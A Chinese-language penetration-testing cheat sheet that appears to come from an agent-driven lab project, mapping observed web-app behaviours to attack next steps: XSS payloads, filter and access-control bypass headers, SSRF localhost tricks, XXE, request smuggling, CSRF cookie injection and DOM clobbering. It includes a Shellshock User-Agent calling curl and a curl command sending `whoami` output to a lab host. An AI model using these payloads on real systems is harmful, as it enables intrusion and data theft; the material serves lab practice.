# 判据速查表（现象 → 判据 → 下一步）

> 用法：**先看现象，再对判据，最后执行"下一步"**。不要从 payload 出发。
> 本表只收录本轮靶场里被验证过的判据（P1–P16），未验证的写在最后"待验证"。

---

## 一、反射与上下文

| 现象 | 判据 | 下一步 |
|---|---|---|
| 输入出现在 `<h1>…</h1>` 里 | HTML 上下文，`<` 未被编码 | 直接试 `<img src=x onerror=alert(1)>`；被拦则查标签白名单 |
| 输入出现在 `value="…"` 里 | 属性上下文，引号可能被实体化 | 看 `"` 是否变成 `&quot;`；是则需事件属性或 `javascript:` |
| 输入出现在 `<script>var x='…'</script>` | JS 字符串上下文 | 试 `\` 转义、`</script>`、`${}`；看是否实体化 |
| 输入出现在 `href="javascript:…"` | JS URL 上下文 | 先测字符黑名单（空格/引号/括号），再构造 |
| 输入出现在 `{{value}}` 且页面有 `ng-app` | Angular 表达式上下文 | `{{7*7}}` → 49 即 CSTI |
| 输入原样反射进 header（CSP `report-uri` 等） | 响应头注入 | 试 `;` 拼接指令 / `\r\n` 注新头 |
| 输入进入 `Set-Cookie` 值 | Cookie 注入 | 试 CRLF 注 `Set-Cookie:`（P3） |

---

## 二、过滤粒度

| 报错 / 现象 | 判据 | 下一步 |
|---|---|---|
| `Tag is not allowed` | 标签白名单 | 换标签：`svg` `a` `animate` `text` `form` `input` |
| `Attribute is not allowed` | 属性黑名单 | 把属性降级成**字符串值**：`<animate attributeName=href values=javascript:alert(1)>` |
| `"` `'` 变 `&quot;` `&apos;` | 输入实体化（HTML 层） | 走框架表达式（Angular）或放行协议（`cid:`/`data:`） |
| 空格被删/被拦 | 字符黑名单 | `/**/`、`//\n`、`%09`、`%0c` |
| `(` `)` 被拦 | 字符黑名单 | 箭头函数 + 逗号表达式；`throw` 造块 |
| `#` 被拦 | 字符黑名单 | 双重编码 `%2523`，让校验层与请求层解码次数错位 |
| `on*` 全被拦 | 事件属性黑名单 | `<animate>` / `<set>` 改属性、`<meta http-equiv=refresh>`、`<form action=javascript:>` |

---

## 三、鉴权 / 访问控制

| 现象 | 判据 | 下一步 |
|---|---|---|
| `GET /admin` → 403，报错来自网关 | 鉴权在代理层 | 加 `X-Original-URL: /admin` / `X-Rewrite-URL` / `X-Forwarded-Prefix` |
| `POST /action` → 401，`GET` 同路径 → 200/302 | 鉴权按 method 配 | 换 verb；参数从 body 搬到 query |
| 两步流程，第一步 401、第二步 200 | 状态位在客户端 | 直接带 `confirmed=true` / `step=2` 打终态 |
| 401 后补 `Referer: https://host/admin` 变 302 | 来源头做鉴权 | 成套试 `Origin` / `X-Requested-With` / `X-Forwarded-*` |
| 302 到 `/login` | 需要有效会话 | 先登录再重放；别把 302 当成功 |
| 管理员页面 200 但列表为空 | 可能是权限过滤 | 换 `id` / `tenant` / `role` 参数验证 |

---

## 四、SSRF

| 现象 | 判据 | 下一步 |
|---|---|---|
| `url=` 参数拒绝 `127.0.0.1` | 黑名单 | `http://127.1/`、`[::1]`、`0x7f000001`、`2130706433`、`localhost.` |
| 只允许某域名 | 白名单 | `http://whitelisted@127.0.0.1/`、`http://127.0.0.1#@whitelisted/`、`%2523` 双重编码 |
| 只回显"连接失败" | 盲 SSRF | 扫内网段（`192.168.x.1-254`）+ 用 UA/Referer 投命令做自证 |
| 出网被平台/防火墙拦（webhook/dnslog 0 命中） | 外带通道不可用 | **让目标回连业务系统**：`curl -d "answer=$(whoami)" https://LAB/submitSolution` |
| 目标机上有 bash CGI | Shellshock | `User-Agent: () { :; }; /usr/bin/curl …` |

---

## 五、XXE

| 现象 | 判据 | 下一步 |
|---|---|---|
| XML 可提交但无回显 | 盲 XXE | 先试外部实体 + 报错回显 |
| 报错是 `java.io.FileNotFoundException` | Java 解析器 | 参数实体 + 本地 DTD 复用 |
| 外部 DTD 被禁 | 只放行本地已知 DTD | 引用 `/usr/share/yelp/dtd/docbookx.dtd`，重定义 `ISOamso` |
| 需要读文件 | 报错回显最稳 | 把内容拼进 `file:///nonexistent/<内容>` 触发异常 |

---

## 六、请求走私 / 缓存

| 现象 | 判据 | 下一步 |
|---|---|---|
| 前端 h2、后端 h1.1，经典 CL.TE 无效 | 后端连接不复用 | 改走**请求隧道**（HEAD + Content-Length） |
| 头名能注入、头值被 `RST_STREAM` | 只有头名通路 | 头名里塞 CRLF 造第二个请求 |
| 需要读回隧道响应 | HEAD 的 CL 决定读多少字节 | 外层资源 CL 要小于隧道响应长度 |
| 前端不认 chunked，后端认 | CL.TE | `POST` + `Content-Length: <实际body>` + `Transfer-Encoding: chunked` |
| 想让缓存被污染 | 响应归属 | **同连接管道化**：走私请求 + 目标静态资源 GET |
| 走私响应 302 但缓存没变 | 302 被前一个请求吃掉 | 把目标资源请求放进同一批写入 |

---

## 七、客户端框架 / 状态

| 现象 | 判据 | 下一步 |
|---|---|---|
| `<body ng-app ng-csp>` | Angular 解释器模式，CSP 挡不住表达式 | `ng-focus` + `$event.composedPath()` + `orderBy`（P8） |
| 页面有 `window.X \|\| {默认值}` | 全局变量可被 DOM 遮蔽 | `<a id=X><a id=X name=avatar href="cid:&quot;onerror=…">`（P12） |
| 净化器遍历 `element.attributes` | 属性可被遮蔽 | `<form id=x><input id=attributes>`（P11） |
| 表单有 `csrf` 隐藏域 | 有 token ≠ 有防护 | 换 cookie 重放 / 换会话重放，看 token 绑在哪一层 |
| token 绑在非会话 cookie | 可自签 token | 注入 `Set-Cookie: csrfKey=…` + 自己的 token（P3） |
| 评论/列表由 JS 异步加载 | 服务端响应里搜不到 payload 是正常的 | 投递页加 500ms 延迟再触发 |

---

## 八、待验证（本轮未结，不要当结论用）

| 方向 | 当前状态 |
|---|---|
| Angular 1.4.4 在 `charAt` 被覆写后是否还有不经 `Function` 的执行路径 | 未证实；官方 payload 在本实例自伤 |
| 0.CL 残留能否投递给下一个客户端请求 | 未证实；需 Turbo Intruder 级连接控制 |
| 50+ 子 Agent 的拆分方式是否优于 5 个精专角色 | 未验证；见 `05-计划/研究体系总规划.md` 的评估设计 |
